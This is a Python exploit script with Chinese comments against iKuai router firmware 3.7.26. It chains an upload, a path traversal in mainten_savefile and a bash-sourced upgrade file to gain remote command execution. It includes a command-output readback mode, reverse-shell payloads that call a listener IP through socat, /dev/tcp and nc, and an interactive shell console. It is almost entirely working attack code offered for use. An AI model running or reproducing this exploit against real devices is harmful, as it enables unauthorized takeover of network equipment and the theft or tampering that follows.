#!/usr/bin/env python3
"""
iKuai 3.7.26 - mainten_savefile 路径遍历 -> upgrade/fileinfo 代码执行
=====================================================================
链路:
  1. /Action/upload           上传任意内容 -> /tmp/iktmp/import/<name>
  2. ac_upgrade/mainten_savefile
     origname = ../../iktmp/upgrade/fileinfo
     -> mv 无过滤，落点 /tmp/iktmp/upgrade/fileinfo
  3. upgrade/update_file      -> upgrade.sh:82  `. $UPDATE_DIR/fileinfo`
     -> bash source，内容被执行

关键点:
  * func_api.sh 用 ErrMsg=$(... 2>/dev/null) 捕获脚本 stdout，
    输出会原样回显到 {"Result":..,"ErrMsg":"..."}，所以命令执行结果
    可以 base64 后直接读回，不必开反弹 shell。
  * update_file 之后会 clean_file -> rm -rf /tmp/iktmp/upgrade/*，
    所以每次执行都要重新写入 fileinfo。

用法:
  # 只验证能否写进 /tmp/iktmp/upgrade/（不执行任何内容）
  python fileinfo_rce_3726.py 192.168.9.1 <sess> --check

  # 执行单条命令并回读输出
  python fileinfo_rce_3726.py 192.168.9.1 <sess> --cmd "id; uname -a"

  # 反弹 shell（位置参数，跟原 POC 一致）
  python fileinfo_rce_3726.py 192.168.9.1:80 <sess> 192.168.9.100 1234

  # 清理：写一份无害 fileinfo 再触发一次，借 clean_file 把它删掉
  python fileinfo_rce_3726.py 192.168.9.1 <sess> --cleanup
"""

import argparse
import base64
import json
import random
import re
import select
import socket
import ssl
import string
import sys
import urllib.error
import urllib.parse
import urllib.request

RESULT_OK = {10000, 30000}
TARGET_FILEINFO = "../../iktmp/upgrade/fileinfo"


def rnd(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def tls_ctx(url):
    if urllib.parse.urlparse(url).scheme.lower() == "https":
        return ssl._create_unverified_context()
    return None


def http(url, session, method="GET", data=None, content_type=None, files=None, timeout=30):
    headers = {"Cookie": f"sess_key={session}"}

    if files:
        boundary = "----WebKitFormBoundary" + rnd(16)
        headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"
        parts = []
        for field, (fname, content, mime) in files.items():
            parts.append(f"--{boundary}".encode())
            parts.append(
                f'Content-Disposition: form-data; name="{field}"; filename="{fname}"'.encode()
            )
            parts.append(f"Content-Type: {mime}".encode())
            parts.append(b"")
            parts.append(content if isinstance(content, bytes) else content.encode())
        parts.append(f"--{boundary}--".encode())
        parts.append(b"")
        data = b"\r\n".join(parts)
    elif content_type:
        headers["Content-Type"] = content_type

    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=tls_ctx(url)) as r:
            raw = r.read()
            return {"status": r.status, "body": raw.decode("utf-8", "replace"), "raw": raw}
    except urllib.error.HTTPError as e:
        raw = e.read()
        return {"status": e.code, "body": raw.decode("utf-8", "replace"), "raw": raw}
    except Exception as e:
        return {"status": 0, "body": "", "raw": b"", "err": str(e)}


def api(base, session, func, action, param=None, timeout=30):
    payload = {"func_name": func, "action": action, "param": param or {}}
    r = http(f"{base}/Action/call", session, method="POST",
             data=json.dumps(payload).encode(), content_type="application/json",
             timeout=timeout)
    try:
        r["json"] = json.loads(r["body"]) if r["body"] else None
    except json.JSONDecodeError:
        r["json"] = None
    return r


def upload(base, session, name, content):
    r = http(f"{base}/Action/upload", session, method="POST",
             files={name: (name, content, "text/plain")})
    try:
        r["json"] = json.loads(r["body"]) if r["body"] else None
    except json.JSONDecodeError:
        r["json"] = None
    return r


def result_of(r):
    j = r.get("json") or {}
    return j.get("Result"), j.get("ErrMsg")


# ---------------------------------------------------------------- 基座

def resolve_base(target, session):
    for scheme in ("http", "https"):
        base = f"{scheme}://{target}"
        r = api(base, session, "ikapi", "show", {"TYPE": "basic_info"})
        if r["status"] and r["status"] < 500:
            return base, r
    return None, None


def plant(base, session, body, origname=TARGET_FILEINFO):
    """上传 body 并搬到 origname。返回 (Result, ErrMsg)。"""
    name = f"fi_{rnd()}.txt"
    r = upload(base, session, name, body)
    r0, m0 = result_of(r)
    if r0 not in RESULT_OK:
        return None, f"upload failed: {r['body'][:200]}"

    r = api(base, session, "ac_upgrade", "mainten_savefile",
            {"filename": name, "origname": origname})
    return result_of(r)


def trigger(base, session):
    """调用 upgrade/update_file，让 upgrade.sh source 掉 fileinfo。"""
    return api(base, session, "upgrade", "update_file", {}, timeout=90)


# ---------------------------------------------------------------- 模式

BENIGN = """firmwareid=0
UPGRADE_FIRMWARE[0]="/bin/true"
"""


def do_check(base, session):
    print("[*] 写入 /tmp/iktmp/upgrade/fileinfo（内容无害，不触发执行）")
    res, msg = plant(base, session, BENIGN)
    print(f"    mainten_savefile -> Result={res} ErrMsg={msg}")

    if res is None:
        print("    [FAIL] 上传阶段就失败了")
        return False

    # 反向对照：mv 到不存在的目录应当失败(30001)，以此证明 30000 代表目录真实存在
    bogus = f"../../iktmp/__noexist_{rnd()}/fileinfo"
    print(f"[*] 反向对照：origname={bogus}")
    res2, msg2 = plant(base, session, BENIGN, origname=bogus)
    print(f"    mainten_savefile -> Result={res2} ErrMsg={msg2}")

    ok = res in RESULT_OK and res2 not in RESULT_OK
    if ok:
        print("    [PASS] 30000 且对照失败 -> /tmp/iktmp/upgrade/ 存在且写入成功")
    elif res not in RESULT_OK:
        print("    [FAIL] 目标目录写入失败")
    else:
        print("    [!] 对照也返回 30000，判定不可靠，需人工复核")

    print()
    print("    注意：fileinfo 已留在设备上（无害内容）。")
    print("          可用 --cleanup 触发一次把它清掉。")
    return ok


def do_cmd(base, session, cmd):
    print(f"[*] 执行: {cmd}")
    # 输出经 base64 单行化，避免破坏 func_api 手拼的 JSON
    # update_file 末尾会执行 ${UPGRADE_FIRMWARE[firmwareid]}，
    # 用 false 让它返回非零：Exec_Return 在成功时会把 ErrMsg 覆盖成 "Success"
    # 并丢弃 stdout，只有非零退出才会把 stdout 留在 ErrMsg 里。
    body = (
        "firmwareid=0\n"
        'UPGRADE_FIRMWARE[0]="false"\n'
        'echo "IKOUT:$( { %s\n} 2>&1 | base64 | tr -d \'\\n\')"\n' % cmd
    )

    res, msg = plant(base, session, body)
    print(f"    plant -> Result={res} ErrMsg={msg}")
    if res not in RESULT_OK:
        print("    [FAIL] fileinfo 写入失败")
        return False

    r = trigger(base, session)
    print(f"    update_file -> HTTP {r['status']}")

    m = re.search(r"IKOUT:([A-Za-z0-9+/=]*)", r["body"])
    if not m:
        print("    [!] 响应中未找到 IKOUT 标记，原始响应如下：")
        print("    " + r["body"][:600])
        return False

    out = base64.b64decode(m.group(1) + "=" * (-len(m.group(1)) % 4)).decode("utf-8", "replace")
    print()
    print("---------- 命令输出 ----------")
    print(out.rstrip("\n"))
    print("------------------------------")
    return True


def do_cleanup(base, session):
    print("[*] 写入无害 fileinfo 并触发一次，借 clean_file 清除残留")
    res, msg = plant(base, session, BENIGN)
    print(f"    plant -> Result={res} ErrMsg={msg}")
    r = trigger(base, session)
    print(f"    update_file -> HTTP {r['status']}  {r['body'][:120]}")
    print("    已清理（clean_file: rm -rf /tmp/iktmp/upgrade/*）")


def build_shell(ip, port):
    return """firmwareid=0
UPGRADE_FIRMWARE[0]="/bin/true"
( /usr/bin/socat exec:'/bin/sh -i',pty,stderr,setsid,sigint,sane tcp:{ip}:{port} >/dev/null 2>&1 & ) >/dev/null 2>&1
( /bin/bash -c 'exec /bin/bash -i >/dev/tcp/{ip}/{port} 0<&1 2>&1' >/dev/null 2>&1 & ) >/dev/null 2>&1
( rm -f /tmp/.ikf; /usr/bin/mkfifo /tmp/.ikf 2>/dev/null; /bin/sh -i </tmp/.ikf 2>&1 | /usr/bin/nc {ip} {port} >/tmp/.ikf ) >/dev/null 2>&1 &
""".format(ip=ip, port=port)


def do_shell(base, session, ip, port):
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind(("0.0.0.0", port))
    except OSError as e:
        print(f"[-] 无法监听 {port}: {e}")
        return
    srv.listen(5)
    print(f"[+] 监听 0.0.0.0:{port}")

    res, msg = plant(base, session, build_shell(ip, port))
    print(f"    plant -> Result={res} ErrMsg={msg}")
    if res not in RESULT_OK:
        srv.close()
        return

    r = trigger(base, session)
    print(f"    update_file -> HTTP {r['status']}")

    srv.settimeout(30)
    print("[*] 等待回连 ...")
    try:
        conn, addr = srv.accept()
    except socket.timeout:
        print("[-] 30s 内无回连。检查：socat 是否存在 / 出站是否被拦 / 监听 IP 是否正确")
        srv.close()
        return

    print(f"[+] 回连来自 {addr[0]}:{addr[1]}")
    srv.close()
    interactive(conn)


ECHO_LOCAL = False


def interactive(sock):
    """跨平台交互控制台。

    Windows 不能用 select() 监听 stdin（只接受 socket），必须走 msvcrt；
    POSIX 走 termios cbreak。Ctrl+] 退出本地。
    """
    sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    sock.setblocking(False)

    print()
    print("=" * 56)
    print("  已连接   Ctrl+] 退出本地控制台")
    print("=" * 56)
    print()
    sys.stdout.flush()

    # 拿到的是无 tty 的管道 shell，换成交互式 sh 并给个短提示符
    bootstrap = (
        b"export TERM=xterm-256color; "
        b"export PS1='[ikuai] # '; "
        b"export PS2='> '; "
        b"exec /bin/sh -i\n"
    )
    try:
        sock.sendall(bootstrap)
    except OSError:
        print("[-] 初始化远程 shell 失败")
        sock.close()
        return

    def out(data):
        # 先冲掉文本层缓冲，否则 print() 的内容会排在直写 buffer 之后
        sys.stdout.flush()
        sys.stdout.buffer.write(data)
        sys.stdout.buffer.flush()

    def echo(data):
        if not ECHO_LOCAL:
            return
        sys.stdout.flush()
        if data in (b"\r", b"\n"):
            sys.stdout.buffer.write(b"\n")
        elif data in (b"\x08", b"\x7f"):
            sys.stdout.buffer.write(b"\b \b")
        elif data not in (b"\x03", b"\x1d"):
            sys.stdout.buffer.write(data)
        sys.stdout.buffer.flush()

    try:
        if sys.platform == "win32":
            import msvcrt

            while True:
                readable, _, _ = select.select([sock], [], [], 0.03)
                if sock in readable:
                    try:
                        data = sock.recv(4096)
                    except BlockingIOError:
                        data = None
                    except OSError:
                        print("\n[-] 连接断开")
                        break
                    if data == b"":
                        print("\n[-] 对端关闭")
                        break
                    if data:
                        out(data)

                while msvcrt.kbhit():
                    ch = msvcrt.getwch()
                    if ch == "\x1d":
                        print("\n[*] 退出")
                        return
                    if ch in ("\x00", "\xe0"):
                        # 方向键/F 键等扩展键，管道 shell 处理不了，丢弃
                        if msvcrt.kbhit():
                            msvcrt.getwch()
                        continue
                    raw = ("\n" if ch == "\r" else ch).encode("utf-8", errors="ignore")
                    echo(raw)
                    try:
                        sock.sendall(raw)
                    except OSError:
                        print("\n[-] 发送失败，连接已断")
                        return
        else:
            import termios
            import tty

            fd = sys.stdin.fileno()
            old = termios.tcgetattr(fd)
            try:
                tty.setcbreak(fd)
                while True:
                    readable, _, _ = select.select([sock, fd], [], [])
                    if sock in readable:
                        try:
                            data = sock.recv(4096)
                        except BlockingIOError:
                            data = None
                        except OSError:
                            print("\n[-] 连接断开")
                            break
                        if data == b"":
                            print("\n[-] 对端关闭")
                            break
                        if data:
                            out(data)

                    if fd in readable:
                        raw = sys.stdin.buffer.read(1)
                        if raw == b"\x1d":
                            print("\n[*] 退出")
                            return
                        if raw == b"\r":
                            raw = b"\n"
                        echo(raw)
                        try:
                            sock.sendall(raw)
                        except OSError:
                            print("\n[-] 发送失败，连接已断")
                            break
            finally:
                termios.tcsetattr(fd, termios.TCSADRAIN, old)
    except KeyboardInterrupt:
        print("\n[*] 退出")
    finally:
        sock.close()


# ---------------------------------------------------------------- main

def main():
    ap = argparse.ArgumentParser(add_help=False)
    ap.add_argument("target")
    ap.add_argument("session")
    ap.add_argument("listener_ip", nargs="?", help="省略则只做验证/执行，不反弹")
    ap.add_argument("listener_port", nargs="?", type=int)
    ap.add_argument("--check", action="store_true", help="只验证写入，不执行")
    ap.add_argument("--cmd", metavar="CMD", help="执行单条命令并回读输出")
    ap.add_argument("--shell", nargs=2, metavar=("IP", "PORT"), help="反弹 shell")
    ap.add_argument("--cleanup", action="store_true", help="清除设备上的 fileinfo")
    ap.add_argument("--echo", action="store_true", help="强制本地回显（远端不回显时用）")
    args = ap.parse_args()

    global ECHO_LOCAL
    ECHO_LOCAL = args.echo

    print("=" * 66)
    print("  iKuai 3.7.26  fileinfo 代码执行")
    print("=" * 66)

    base, pre = resolve_base(args.target.rstrip("/"), args.session)
    if not base:
        print("[-] 目标不可达")
        sys.exit(1)
    res, msg = result_of(pre)
    info = ((pre.get("json") or {}).get("Data") or {}).get("basic_info") or {}
    print(f"  设备   : {info.get('firmware', '?')}  ver={info.get('router_ver', '?')}")
    print(f"  会话   : Result={res} {'有效' if res in RESULT_OK else '异常'}")
    print(f"  入口   : {base}/Action/call")
    print()

    if args.check:
        sys.exit(0 if do_check(base, args.session) else 1)
    if args.cleanup:
        do_cleanup(base, args.session)
        return
    if args.cmd:
        sys.exit(0 if do_cmd(base, args.session, args.cmd) else 1)
    if args.shell:
        do_shell(base, args.session, args.shell[0], int(args.shell[1]))
        return
    if args.listener_ip and args.listener_port:
        do_shell(base, args.session, args.listener_ip, args.listener_port)
        return

    print("用法:")
    print("  <target> <sess> <ip> <port>   反弹 shell（位置参数，同原 POC）")
    print("  <target> <sess> --check       只验证写入，不执行")
    print('  <target> <sess> --cmd "id"    执行命令并回读输出')
    print("  <target> <sess> --cleanup     清除设备上的 fileinfo")
    print("  --echo                        强制本地回显")


if __name__ == "__main__":
    main()
